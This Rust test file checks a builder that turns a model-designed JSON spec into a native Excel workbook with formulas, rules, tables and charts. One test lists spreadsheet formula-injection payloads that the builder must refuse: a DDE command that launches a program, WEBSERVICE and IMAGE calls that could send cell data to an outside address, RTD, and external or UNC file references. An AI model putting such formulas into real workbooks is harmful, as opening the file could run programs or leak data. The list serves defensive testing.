//! A workbook the model designed must reach Excel as the real thing: formulas that
//! compute, rules, dropdowns, a table with its own header, a native chart.

use super::super::tests_support::zip_entry;
use super::super::workbook_build;
use super::*;
use serde_json::json;

fn write(book: Value) -> Result<(tempfile::TempDir, std::path::PathBuf), String> {
    let book: Workbook = serde_json::from_value(book).map_err(|e| e.to_string())?;
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("book.xlsx");
    std::fs::write(&path, workbook_build::build(&book)?).unwrap();
    Ok((dir, path))
}

fn one_cell(value: &str) -> Value {
    json!({"sheets": [{"name": "S", "cells": [{"at": "A1", "value": value}]}]})
}

#[test]
fn every_part_of_the_design_is_native_in_the_file() {
    let (_dir, path) = write(json!({
        "styles": {
            "head": {"bold": true, "color": "#FFFFFF", "fill": "#0E6E5C"},
            "money": {"num": "₱#,##0"}, "day": {"num": "yyyy-mm-dd"},
            "over": {"color": "#9C1C1C"}
        },
        "sheets": [{
            "name": "Budget", "freeze": "A3", "columns": {"A": 26, "B:C": 14}, "heights": {"1": 30},
            "cells": [
                {"at": "A1", "value": "Budget 2026", "merge": "A1:D1"},
                {"at": "A2", "rows": [["Item", "Plan", 2025, "Due"]], "style": "head"},
                {"at": "A3", "cols": [null, "money", "money", "day"],
                 "rows": [["Cloud", 96000, 91500, "2026-03-01"], ["Total", "=SUM(B3:B3)", "=B3-C3", null]]}
            ],
            "rules": [{"range": "C3:C4", "formula": "=C3<0", "style": "over"},
                      {"range": "B3:B4", "bar": "#7FC4B6"}],
            "dropdowns": [{"range": "D4", "list": ["On track", "Over"]}],
            "tables": ["A2:D3"],
            "charts": [{"kind": "column", "at": "F2", "title": "Plan",
                        "series": [{"name": "Plan", "categories": "A3:A4", "values": "Budget!$B$3:$B$4", "color": "#0E6E5C"}]}]
        }]
    }))
    .unwrap();
    let sheet = zip_entry(&path, "xl/worksheets/sheet1.xml");
    for part in [
        "<f>SUM(B3:B3)</f>",
        "<mergeCell ref=\"A1:D1\"/>",
        "<conditionalFormatting sqref=\"C3:C4\">",
        "<dataBar>",
        "<dataValidation type=\"list\"",
        "state=\"frozen\"",
        "<v>46082</v>", // 1 March 2026 as Excel counts days: a date, not text
    ] {
        assert!(sheet.contains(part), "missing {part}: {sheet}");
    }
    let table = zip_entry(&path, "xl/tables/table1.xml");
    assert!(
        table.contains("name=\"Item\"") && table.contains("name=\"2025\""),
        "{table}"
    );
    let chart = zip_entry(&path, "xl/charts/chart1.xml");
    assert!(
        chart.contains("0E6E5C") && chart.contains("Budget!$B$3:$B$4"),
        "{chart}"
    );
    assert!(zip_entry(&path, "xl/styles.xml").contains("₱#,##0"));
}

/// The text of a workbook may come from a web page. These formulas would fetch an
/// address, read another file or start a program when the owner opens the workbook.
#[test]
fn formulas_that_reach_outside_the_workbook_are_refused() {
    for bad in [
        "=WEBSERVICE(\"https://example.com/?q=\"&A1)",
        "=_xlfn.IMAGE(\"https://example.com/a.png\")",
        "=1+webservice (\"https://example.com\")",
        "=cmd|'/c calc'!A0",
        "='[other.xlsx]Sheet 1'!A1",
        "='[other.xlsx]It''s'!A1",
        "='\\\\host\\share\\[other.xlsx]S'!A1",
        "='C:\\files\\other.xlsx'!Total",
        "=[other.xlsx]Sheet1!A1",
        "=other.xlsx!Total",
        "=RTD(\"prog\",,\"x\")",
    ] {
        let error = write(one_cell(bad)).err().unwrap_or_default();
        assert!(error.contains("reaches outside"), "{bad}: {error}");
        assert!(error.contains("A1"), "names the cell: {error}");
        let rule = json!({"sheets": [{"name": "S", "rules": [{"range": "A1", "formula": bad}]}]});
        assert!(write(rule).is_err(), "in a rule too: {bad}");
    }
    let chart = |title: &str, name: &str, values: &str| {
        let series = json!([{"name": name, "categories": "A1:A2", "values": values}]);
        let chart = json!({"kind": "line", "at": "A1", "title": title, "series": series});
        write(json!({"sheets": [{"name": "S", "charts": [chart]}]}))
    };
    let other = "=[other.xlsx]Sheet1!$A$1";
    assert!(chart("Up 5%!", "Plan", "S!B1:B2").is_ok());
    assert!(chart(other, "Plan", "B1:B2").is_err());
    assert!(chart("Up", other, "B1:B2").is_err());
    let error = chart("Up", "Plan", "'[other.xlsx]Sheet1'!B1:B2").unwrap_err();
    assert!(error.contains("no sheet"), "{error}");
}

/// Excel won't open a sheet with both: the library writes them in the wrong order.
#[test]
fn a_coloured_tab_and_a_page_fit_never_meet_in_one_sheet() {
    let sheet = |extra: Value| {
        let mut sheet = json!({"name": "S", "cells": [{"at": "A1", "value": 1}]});
        sheet
            .as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        let (_dir, path) = write(json!({"sheets": [sheet]})).unwrap();
        zip_entry(&path, "xl/worksheets/sheet1.xml")
    };
    let (tab, plain) = (sheet(json!({"tab": "#0E6E5C"})), sheet(json!({})));
    assert!(tab.contains("0E6E5C") && !tab.contains("fitToPage"));
    assert!(plain.contains("fitToPage"));
}

#[test]
fn ordinary_formulas_and_text_with_the_same_marks_still_work() {
    for good in [
        "=SUM(Budget[Amount])",
        "=IF(A2=\"[draft]!\",\"a|b\",\"WEBSERVICE(\")",
        "=XLOOKUP(A2,B:B,C:C)",
        "='Other sheet'!B2*2",
        "='A'!B1/C1+'B C'!D1+Budget[Amount]*S!A2",
        "a | b [c]!",
    ] {
        write(one_cell(good)).unwrap_or_else(|e| panic!("{good}: {e}"));
    }
}

#[test]
fn a_mistake_comes_back_as_a_sentence_that_says_where() {
    let sheet = |part: Value| {
        let mut sheet = json!({"name": "Plan"});
        sheet
            .as_object_mut()
            .unwrap()
            .extend(part.as_object().unwrap().clone());
        write(json!({"styles": {"head": {}}, "sheets": [sheet]})).unwrap_err()
    };
    let error = sheet(json!({"cells": [{"at": "B2", "value": 1, "style": "money"}]}));
    assert!(
        error.contains("no style 'money'") && error.contains("head"),
        "{error}"
    );
    let error = sheet(json!({"cells": [{"at": "2B", "value": 1}]}));
    assert!(error.contains("'2B' is not a cell"), "{error}");
    let error = sheet(json!({"tables": ["ZZZZ1:A2"]}));
    assert!(error.contains("ZZZZ1"), "{error}");
    let error = sheet(json!({"charts": [{"kind": "radar", "at": "A1", "series": []}]}));
    assert!(error.contains("no kind 'radar'"), "{error}");
    let error = sheet(json!({"columns": {"É": 3}}));
    assert!(error.contains("not a column"), "{error}");
    assert!(
        write(json!({"sheets": [{"name": "S", "colour": 1}]}))
            .unwrap_err()
            .contains("colour")
    );
}

/// The guide the model reads must not drift from what the tool takes.
#[test]
fn the_workbook_in_the_documents_skill_builds() {
    let guide = regent_skills::infra::bundled::bundled_file("documents", "references/workbook.md");
    let guide = guide.expect("the guide ships with the skill");
    let sample = guide
        .split("```json")
        .nth(1)
        .and_then(|s| s.split("```").next());
    let (_dir, path) = write(serde_json::from_str(sample.unwrap()).unwrap()).unwrap();
    assert!(zip_entry(&path, "xl/worksheets/sheet1.xml").contains("<f>SUM(B4:B5)</f>"));
}
